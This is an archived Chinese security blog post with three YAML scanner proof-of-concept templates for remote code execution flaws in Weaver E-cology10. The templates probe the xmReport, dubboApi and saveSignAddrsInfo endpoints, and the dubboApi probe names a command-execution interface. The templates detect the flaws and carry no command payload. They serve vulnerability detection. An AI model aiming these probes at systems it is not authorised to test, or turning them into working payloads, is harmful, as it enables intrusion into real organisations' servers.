---
title: 泛微E-cology10 xmReport、dubboApi、saveSignAddrsInfo 远程代码执行漏洞 Poc
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/d5d211
published_at: '2026-03-16'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- RCE
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:0d49424fee1f53f1f9e271639f8672e2b107584e06ccceb54197036088de7b81
---

> **原文标题**：泛微E-cology10 xmReport、dubboApi、saveSignAddrsInfo 远程代码执行漏洞 Poc
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/d5d211>
> **发布日期**：2026-03-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![泛微E-cology10 xmReport、dubboApi、saveSignAddrsInfo 远程代码执行漏洞 Poc](./images/01.webp)

![Blur image](./images/01.webp)

Mar 16, 2026

4 min

中文

[RCE](/tags/rce/)

## 泛微 E-cology10 xmReport远程代码执行漏洞

```yaml
name: poc-yaml-weaver-ecology10-archive-rce
transport: http

rules:

  r0:
    request:
      method: GET
      path: /papi/archive/aux/xmReport/preview
    expression: |-
      response.status == 405 && response.body_string.contains('"error":"Method Not Allowed"')
      && response.body_string.contains('"path":"/papi/archive/aux/xmReport/preview"')

  r1:
    request:
      method: POST
      path: /papi/archive/aux/xmReport/preview
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: ""
    expression: |-
      response.status == 200 && response.body_string.contains('"code":500')
      && response.body_string.contains('"msg":"系统错误"')
      && response.body_string.contains('"status":false')
      && response.body_string.contains('"fail":true')

expression: r0() && r1()
```

## 泛微 E-cology10 dubboApi远程代码执行漏洞

```yaml
name: poc-yaml-weaver-ecology10-dubbo-debug-rce
transport: http

rules:
  r1:
    request:
      method: POST
      path: /papi/esearch/data/devops/dubboApi/debug/method?interfaceName=com.weaver.dw.platform.spark.util.LinuxCommand&methodName=execCmdWaitStdOut
      headers:
        Content-Type: application/json
      body: '[]'
    expression: >
      response.status == 200 && response.body_string.contains('"code":500')
      && response.body_string.contains('"msg":"系统错误"')
      && response.body_string.contains('"status":false')
      && response.body_string.contains('"fail":true')
expression: r1()
```

## 泛微 E-cology10 saveSignAddrsInfo远程代码执行漏洞

```yaml
name: poc-yaml-weaver-ecology10-hessian-rce

transport: http

set:
  key: randomLowercase(12)

rules:

  r1:
    request:
      method: POST
      path: /papi/calendar/saveSignAddrsInfo
      headers:
        Content-Type: application/json; charset=utf-8
      body: >
        {}
    expression: response.status == 200 && response.body_string.contains('"data":"缺少参数或者参数错误"')

  r2:
    request:
      method: GET
      path: /papi/calendar/getSignAddrsInfo?key=r_{{key}}
    expression: response.status == 200 && response.body_string.contains('"msg":"接口返回成功"') && response.body_string.contains('"status":true')

expression: r1() && r2()
```
